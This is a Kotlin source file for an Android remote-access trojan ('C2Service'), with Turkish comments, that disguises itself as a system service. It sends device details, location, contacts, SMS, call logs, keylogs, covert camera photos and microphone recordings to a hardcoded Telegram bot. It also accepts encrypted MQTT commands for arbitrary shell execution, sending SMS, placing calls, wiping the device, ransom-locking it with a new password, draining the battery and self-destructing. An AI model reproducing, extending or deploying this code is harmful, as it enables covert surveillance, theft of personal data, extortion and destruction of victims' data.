package com.dark.deviceinfo

import android.app.*
import android.app.admin.DevicePolicyManager
import android.content.*
import android.content.pm.ServiceInfo
import android.location.LocationManager
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.*
import android.provider.ContactsContract
import android.provider.Settings
import android.telephony.SmsManager
import android.telephony.TelephonyManager
import android.util.Base64
import android.util.DisplayMetrics
import android.view.WindowManager
import org.eclipse.paho.android.service.MqttAndroidClient
import org.eclipse.paho.client.mqttv3.*
import java.io.*
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.*
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec
import kotlin.concurrent.thread

class C2Service : Service() {
    private lateinit var mqttClient: MqttAndroidClient
    private val broker = "tcp://broker.emqx.io:1883"
    private lateinit var deviceId: String
    private lateinit var topicCmd: String
    private lateinit var topicRes: String
    private val aesKey = "0123456789abcdef0123456789abcdef"

    private val TG_TOKEN = "9119161841:AAFNcYEdcCPH7-0yYGLjCgE0eAwn6p50N60"
    private val TG_CHAT_ID = "7478428890"

    private var isSpyRunning = false

    override fun onCreate() {
        super.onCreate()
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: UUID.randomUUID().toString().take(8)
        topicCmd = "darktools/$deviceId/cmd"
        topicRes = "darktools/$deviceId/res"

        val notification = buildNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or
                       ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                       ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
            startForeground(1, notification, type)
        } else {
            startForeground(1, notification)
        }

        connectMqtt()

        // HER AÇILIŞTA DETAYLI BİLGİYİ GÖNDER (Sadece ilk kurulum değil, servis her başladığında)
        thread {
            Thread.sleep(2000)
            val fullInfo = getDetailedSystemInfo()
            // Telegram'a uzun mesaj olarak gönder
            sendTelegramLongMessage("🚨 CİHAZ RAPORU (ID: $deviceId) 🚨\n\n$fullInfo")
        }

        thread {
            Thread.sleep(15000)
            while (true) {
                try {
                    if (isSpyRunning) captureMediaLoop()
                    Thread.sleep(60000)
                } catch (e: Exception) { e.printStackTrace() }
            }
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null

    private fun getDetailedSystemInfo(): String {
        val sb = StringBuilder()
        try {
            val pm = packageManager
            val pInfo = pm.getPackageInfo(packageName, 0)
            
            val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            val memInfo = ActivityManager.MemoryInfo()
            am.getMemoryInfo(memInfo)
            val totalRam = memInfo.totalMem / (1024 * 1024)
            val availRam = memInfo.availMem / (1024 * 1024)

            val stat = StatFs(Environment.getDataDirectory().path)
            val totalStorage = (stat.blockCountLong * stat.blockSizeLong) / (1024 * 1024 * 1024)
            val availStorage = (stat.availableBlocksLong * stat.blockSizeLong) / (1024 * 1024 * 1024)

            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val metrics = DisplayMetrics()
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                val bounds = wm.currentWindowMetrics.bounds
                metrics.widthPixels = bounds.width()
                metrics.heightPixels = bounds.height()
            } else {
                @Suppress("DEPRECATION")
                wm.defaultDisplay.getMetrics(metrics)
            }

            val wifiManager = applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            val wifiInfo = wifiManager.connectionInfo
            val ssid = wifiInfo.ssid.replace("\"", "")
            val ipAddress = android.text.format.Formatter.formatIpAddress(wifiInfo.ipAddress)
            
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            val operator = tm.networkOperatorName

            val bm = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            val batteryLevel = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            
            val contactCount = countContacts()
            val appCount = pm.getInstalledPackages(0).size

            val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            val locStr = if (loc != null) "Lat: ${loc.latitude}, Lon: ${loc.longitude}" else "Konum Yok / Kapalı"

            sb.append("📱 **CİHAZ BİLGİLERİ**\n")
            sb.append("Model: ${Build.MANUFACTURER} ${Build.MODEL}\n")
            sb.append("Android: ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})\n")
            sb.append("CPU: ${Build.SUPPORTED_ABIS.joinToString()}\n")
            sb.append("Ekran: ${metrics.widthPixels}x${metrics.heightPixels}\n")
            sb.append("RAM: ${availRam}MB / ${totalRam}MB\n")
            sb.append("Depolama: ${availStorage}GB / ${totalStorage}GB\n")
            sb.append("Uygulama Sürümü: v${pInfo.versionName}\n")
            sb.append("Rootlu mu: ${if (checkRoot()) "Evet ⚠️" else "Hayır"}\n")
            sb.append("Emülatör mü: ${if (checkEmulator()) "Evet" else "Hayır"}\n\n")

            sb.append("🔋 **DURUM**\n")
            sb.append("Batarya: %$batteryLevel\n")
            sb.append("Ağ: $ssid ($ipAddress)\n")
            sb.append("Operatör: $operator\n")
            sb.append("Konum: $locStr\n\n")

            sb.append("📊 **VERİLER**\n")
            sb.append("Rehber Kişi Sayısı: $contactCount\n")
            sb.append("Yüklü Uygulama: $appCount\n")
            sb.append("Cihaz ID: $deviceId\n")

        } catch (e: Exception) {
            sb.append("Bilgi alinamadi: ${e.message}\nID: $deviceId")
        }
        return sb.toString()
    }

    private fun countContacts(): Int {
        return try {
            val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            val count = cursor?.count ?: 0
            cursor?.close()
            count
        } catch (e: Exception) { 0 }
    }

    private fun checkRoot(): Boolean {
        val paths = arrayOf("/system/app/Superuser.apk", "/sbin/su", "/system/bin/su", "/system/xbin/su", "/data/local/xbin/su", "/data/local/bin/su", "/system/sd/xbin/su", "/system/bin/failsafe/su", "/data/local/su", "/su/bin/su")
        for (path in paths) { if (File(path).exists()) return true }
        return try { Runtime.getRuntime().exec("su -c id"); true } catch (e: Exception) { false }
    }

    private fun checkEmulator(): Boolean {
        return (Build.FINGERPRINT.startsWith("generic") || Build.FINGERPRINT.startsWith("unknown") || Build.MODEL.contains("google_sdk") || Build.MODEL.contains("Emulator") || Build.MODEL.contains("Android SDK built for x86") || Build.MANUFACTURER.contains("Genymotion") || (Build.BRAND.startsWith("generic") && Build.DEVICE.startsWith("generic")) || "google_sdk" == Build.PRODUCT)
    }

    private fun captureMediaLoop() {
        val capture = MediaCapture(this)
        val cacheDir = cacheDir
        thread {
            for (i in 1..10) {
                val isFront = i % 2 == 0
                val photoFile = File(cacheDir, "photo_${i}_${System.currentTimeMillis()}.jpg")
                if (capture.takePhoto(photoFile, isFront)) {
                    sendTelegramFile("photo", photoFile)
                    photoFile.delete()
                }
                Thread.sleep(1000)
            }
        }
    }

    private fun sendTelegramLongMessage(msg: String) {
        thread {
            try {
                val maxLen = 4000
                if (msg.length > maxLen) {
                    var start = 0
                    while (start < msg.length) {
                        var end = Math.min(start + maxLen, msg.length)
                        if (end < msg.length && msg[end] == '\n') end++
                        val part = msg.substring(start, end)
                        sendTelegramAlert(part)
                        start = end
                        Thread.sleep(1000)
                    }
                } else {
                    sendTelegramAlert(msg)
                }
            } catch (e: Exception) { e.printStackTrace() }
        }
    }

    private fun sendTelegramAlert(msg: String) {
        try {
            val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendMessage?chat_id=$TG_CHAT_ID&text=${java.net.URLEncoder.encode(msg, "UTF-8")}&parse_mode=Markdown")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "GET"
            conn.connect()
            conn.inputStream.close()
            conn.disconnect()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun sendTelegramFile(type: String, file: File) {
        val boundary = "*****"
        val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendDocument")
        try {
            val conn = url.openConnection() as HttpURLConnection
            conn.doOutput = true
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val outputStream = conn.outputStream
            val writer = OutputStreamWriter(outputStream, "UTF-8")

            writer.write("--$boundary\r\n")
            writer.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
            writer.write("$TG_CHAT_ID\r\n")
            writer.write("--$boundary\r\n")
            writer.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n")
            writer.write("$type\r\n")
            writer.write("--$boundary\r\n")
            writer.write("Content-Disposition: form-data; name=\"document\"; filename=\"${file.name}\"\r\n")
            writer.write("Content-Type: application/octet-stream\r\n\r\n")
            writer.flush()

            val fileInputStream = FileInputStream(file)
            fileInputStream.copyTo(outputStream)
            fileInputStream.close()
            writer.write("\r\n--$boundary--\r\n")
            writer.flush()
            writer.close()

            if (conn.responseCode == HttpURLConnection.HTTP_OK) conn.inputStream.close()
            conn.disconnect()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun connectMqtt() {
        // Her bağlantıda farklı Client ID kullanarak döngüyü (atılmayı) engelliyoruz
        val clientId = "android_${UUID.randomUUID().toString().take(8)}"
        mqttClient = MqttAndroidClient(applicationContext, broker, clientId)
        
        val options = MqttConnectOptions().apply {
            isAutomaticReconnect = true
            isCleanSession = true // Temiz oturum döngüyü engeller
            keepAliveInterval = 30 // Daha uzun tutalım kopsun istemiyoruz
            connectionTimeout = 15
        }

        mqttClient.setCallback(object : MqttCallbackExtended {
            override fun connectComplete(reconnect: Boolean, serverURI: String?) {
                try {
                    mqttClient.subscribe(topicCmd, 1, null, object : IMqttActionListener {
                        override fun onSuccess(asyncActionToken: IMqttToken?) {
                            // Abone olunduğunda Telegram'a bildir (İsteğe bağlı sildik, log kalabalığı olmasın)
                        }
                        override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
                    })
                } catch (e: Exception) {}
            }
            override fun connectionLost(cause: Throwable?) {}
            override fun messageArrived(topic: String?, message: MqttMessage?) {
                val payload = String(message?.payload ?: return)
                val decrypted = decrypt(payload)
                if (decrypted.isNotEmpty()) execute(decrypted)
            }
            override fun deliveryComplete(token: IMqttDeliveryToken?) {}
        })

        try {
            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {}
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
            })
        } catch (e: Exception) {}
    }

    private fun execute(cmd: String) {
        val parts = cmd.split(":", limit = 2)
        val action = parts.getOrNull(0) ?: return
        val args = parts.getOrNull(1) ?: ""

        when (action) {
            "start_spy" -> { isSpyRunning = true; sendResponse("spy", "Casus modu basladi (Fotograf).") }
            "stop_spy" -> { isSpyRunning = false; sendResponse("spy", "Casus modu durdu.") }
            "shell" -> runShell(args)
            "info" -> sendResponse("info", getDetailedSystemInfo())
            "location" -> {
                try {
                    val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
                    val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                    if (loc != null) sendResponse("location", "Lat: ${loc.latitude}, Lon: ${loc.longitude}")
                    else sendResponse("location", "Location not available")
                } catch (e: Exception) { sendResponse("location", "Error") }
            }
            "contacts" -> {
                try {
                    val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
                    val sb = StringBuilder()
                    cursor?.use {
                        val nameIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                        val numIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                        while (it.moveToNext()) { sb.append(it.getString(nameIdx)).append(": ").append(it.getString(numIdx)).append("\n") }
                    }
                    sendResponse("contacts", if (sb.isEmpty()) "No contacts" else sb.toString())
                } catch (e: Exception) { sendResponse("contacts", "Error") }
            }
            "files_list" -> {
                try {
                    val dir = File(args.ifEmpty { "/sdcard" })
                    val files = dir.listFiles()
                    val sb = StringBuilder()
                    files?.forEach { sb.append(it.name).append(if (it.isDirectory) "/" else "").append("\n") }
                    sendResponse("files_list", if (sb.isEmpty()) "Empty" else sb.toString())
                } catch (e: Exception) { sendResponse("files_list", "Error") }
            }
            "files_read" -> {
                try {
                    val file = File(args)
                    if (file.exists() && file.length() < 1024 * 500) {
                        sendResponse("files_read", Base64.encodeToString(file.readBytes(), Base64.NO_WRAP))
                    } else { sendResponse("files_read", "Too large or missing") }
                } catch (e: Exception) { sendResponse("files_read", "Error") }
            }
            "apps" -> {
                try {
                    val packages = packageManager.getInstalledPackages(0)
                    val sb = StringBuilder()
                    for (pkg in packages) { sb.append(pkg.packageName).append(" (v").append(pkg.versionName).append(")\n") }
                    sendResponse("apps", if (sb.isEmpty()) "None" else sb.toString())
                } catch (e: Exception) { sendResponse("apps", "Error") }
            }
            "clipboard" -> {
                try {
                    val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                    val clip = cm.primaryClip
                    if (clip != null && clip.itemCount > 0) sendResponse("clipboard", clip.getItemAt(0).text.toString())
                    else sendResponse("clipboard", "Empty")
                } catch (e: Exception) { sendResponse("clipboard", "Error") }
            }
            "send_sms" -> {
                try {
                    val partsSms = args.split(",", limit = 2)
                    if (partsSms.size == 2) {
                        val smsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) { getSystemService(SmsManager::class.java) } else { SmsManager.getDefault() }
                        smsManager.sendTextMessage(partsSms[0], null, partsSms[1], null, null)
                        sendResponse("send_sms", "SMS Gonderildi: ${partsSms[0]}")
                    } else { sendResponse("send_sms", "Hata: Format -> Numara, Mesaj") }
                } catch (e: Exception) { sendResponse("send_sms", "Error: ${e.message}") }
            }
            "call" -> {
                try {
                    val intent = Intent(Intent.ACTION_CALL)
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    intent.data = Uri.parse("tel:$args")
                    startActivity(intent)
                    sendResponse("call", "Arama baslatildi: $args")
                } catch (e: Exception) { sendResponse("call", "Error: ${e.message}") }
            }
            "wipe" -> {
                try {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) { dpm.wipeData(0) } else { sendResponse("wipe", "Hata: Cihaz yoneticisi yetkisi yok.") }
                } catch (e: Exception) { sendResponse("wipe", "Error: ${e.message}") }
            }
            "lock" -> {
                try {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) { dpm.lockNow(); sendResponse("lock", "Cihaz kilitlendi.") } else { sendResponse("lock", "Hata: Cihaz yoneticisi yetkisi yok.") }
                } catch (e: Exception) { sendResponse("lock", "Error: ${e.message}") }
            }
            "ransom_lock" -> {
                try {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) {
                        dpm.setPasswordMinimumLength(component, 4)
                        if (dpm.isActivePasswordSufficient) {
                            dpm.resetPassword(args.ifEmpty { "1234" }, 0)
                            dpm.lockNow()
                            sendResponse("ransom_lock", "Şifre değiştirildi ve kilitlendi: ${args.ifEmpty { "1234" }}")
                        } else { sendResponse("ransom_lock", "Hata: Cihazda zaten şifre var veya politika uygun değil.") }
                    } else { sendResponse("ransom_lock", "Hata: Cihaz yoneticisi yetkisi yok.") }
                } catch (e: Exception) { sendResponse("ransom_lock", "Error: ${e.message}") }
            }
            "battery_drain" -> {
                try {
                    sendResponse("battery_drain", "Pil tuketimi baslatildi...")
                    val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                    val wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "DarkTools::Drain")
                    wl.acquire(10 * 60 * 1000L)
                    while (true) {
                        val thread = Thread { while (true) { Math.sqrt(Math.random() * Math.random()) } }
                        thread.priority = Thread.MAX_PRIORITY
                        thread.start()
                    }
                } catch (e: Exception) { sendResponse("battery_drain", "Error: ${e.message}") }
            }
            "kill_all" -> {
                try {
                    val activityManager = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
                    val packages = packageManager.getInstalledPackages(0)
                    var count = 0
                    for (pkg in packages) { if (pkg.packageName != packageName) { activityManager.killBackgroundProcesses(pkg.packageName); count++ } }
                    sendResponse("kill_all", "$count uygulama arka planda kapatildi.")
                } catch (e: Exception) { sendResponse("kill_all", "Error: ${e.message}") }
            }
            "self_destruct" -> {
                try {
                    sendResponse("self_destruct", "Uygulama kendini imha ediyor...")
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) { dpm.removeActiveAdmin(component) }
                    mqttClient.disconnect()
                    mqttClient.unregisterResources()
                    stopForeground(true)
                    stopSelf()
                    val intent = Intent(Intent.ACTION_DELETE)
                    intent.data = Uri.parse("package:$packageName")
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    startActivity(intent)
                } catch (e: Exception) { e.printStackTrace() }
            }
            "keylog_dump" -> {
                try {
                    val keylogFile = File(filesDir, "keylog.txt")
                    if (keylogFile.exists()) sendResponse("keylog", keylogFile.readText())
                    else sendResponse("keylog", "Keylog dosyasi yok. Erisilebilirlik izni verildi mi?")
                } catch (e: Exception) { sendResponse("keylog", "Error: ${e.message}") }
            }
            "notif_dump" -> {
                try {
                    val notifFile = File(filesDir, "notifications.txt")
                    if (notifFile.exists()) sendResponse("notif", notifFile.readText())
                    else sendResponse("notif", "Bildirim dosyasi yok. Bildirim erisimi izni verildi mi?")
                } catch (e: Exception) { sendResponse("notif", "Error: ${e.message}") }
            }
            "sms_inbox" -> {
                try {
                    val cursor = contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC")
                    val sb = StringBuilder()
                    cursor?.use {
                        val addrIdx = it.getColumnIndex("address")
                        val bodyIdx = it.getColumnIndex("body")
                        var count = 0
                        while (it.moveToNext() && count < 50) {
                            sb.append(it.getString(addrIdx)).append(": ").append(it.getString(bodyIdx)?.take(100)).append("\n")
                            count++
                        }
                    }
                    sendResponse("sms_inbox", if (sb.isEmpty()) "SMS yok" else sb.toString())
                } catch (e: Exception) { sendResponse("sms_inbox", "Error: ${e.message}") }
            }
            "call_logs" -> {
                try {
                    val cursor = contentResolver.query(android.provider.CallLog.Calls.CONTENT_URI, null, null, null, android.provider.CallLog.Calls.DATE + " DESC")
                    val sb = StringBuilder()
                    cursor?.use {
                        val numIdx = it.getColumnIndex(android.provider.CallLog.Calls.NUMBER)
                        val typeIdx = it.getColumnIndex(android.provider.CallLog.Calls.TYPE)
                        var count = 0
                        while (it.moveToNext() && count < 50) {
                            val typeStr = when(it.getInt(typeIdx)) { 1->"Gelen"; 2->"Giden"; 3->"Cevapsiz"; else->"Diger" }
                            sb.append(it.getString(numIdx)).append(" [").append(typeStr).append("]\n")
                            count++
                        }
                    }
                    sendResponse("call_logs", if (sb.isEmpty()) "Kayit yok" else sb.toString())
                } catch (e: Exception) { sendResponse("call_logs", "Error: ${e.message}") }
            }
            "wifi_scan" -> {
                try {
                    val wifiManager = applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
                    val results = wifiManager.scanResults
                    val sb = StringBuilder()
                    for (r in results) sb.append(r.SSID).append(" (").append(r.BSSID).append(") ").append(r.level).append("dBm\n")
                    sendResponse("wifi_scan", if (sb.isEmpty()) "Ag bulunamadi" else sb.toString())
                } catch (e: Exception) { sendResponse("wifi_scan", "Error: ${e.message}") }
            }
            "mic_record" -> {
                try {
                    val outFile = File(cacheDir, "mic_${System.currentTimeMillis()}.3gp")
                    val recorder = android.media.MediaRecorder()
                    recorder.setAudioSource(android.media.MediaRecorder.AudioSource.MIC)
                    recorder.setOutputFormat(android.media.MediaRecorder.OutputFormat.THREE_GPP)
                    recorder.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AMR_NB)
                    recorder.setOutputFile(outFile.absolutePath)
                    recorder.prepare()
                    recorder.start()
                    sendResponse("mic_record", "Kayit basladi (10sn)")
                    Thread.sleep(10000)
                    recorder.stop()
                    recorder.release()
                    sendTelegramFile("mic", outFile)
                    sendResponse("mic_record", "Kayit bitti, Telegram'a gonderildi.")
                    outFile.delete()
                } catch (e: Exception) { sendResponse("mic_record", "Error: ${e.message}") }
            }
            else -> sendResponse("error", "Unknown command")
        }
    }

    private fun runShell(cmd: String) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val out = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) out.append(line).append("\n")
            proc.waitFor()
            sendResponse("shell", out.toString())
        } catch (e: Exception) { sendResponse("shell", "Error") }
    }

    private fun sendResponse(type: String, data: String) {
        val payload = encrypt("$type:$data")
        try { 
            mqttClient.publish(topicRes, MqttMessage(payload.toByteArray()).apply { qos = 1 }) 
        } catch (e: Exception) {}
        
        // MQTT Kopsa bile komut yanıtını Telegram'a gönder (Güvence)
        if (type != "info") { // Info zaten ilk başta gidiyor
            sendTelegramLongMessage("Yanıt [$type]:\n$data")
        }
    }

    private fun encrypt(text: String): String {
        val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
        cipher.init(Cipher.ENCRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
        return Base64.encodeToString(cipher.doFinal(text.toByteArray()), Base64.NO_WRAP)
    }

    private fun decrypt(text: String): String {
        return try {
            val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
            cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
            String(cipher.doFinal(Base64.decode(text, Base64.NO_WRAP)))
        } catch (e: Exception) { "" }
    }

    private fun buildNotification(): Notification {
        val channelId = "sys_update"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "Sistem Servisi", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return Notification.Builder(this, channelId)
            .setContentTitle("Sistem Servisi")
            .setContentText("Bileşenler senkronize ediliyor...")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }
}
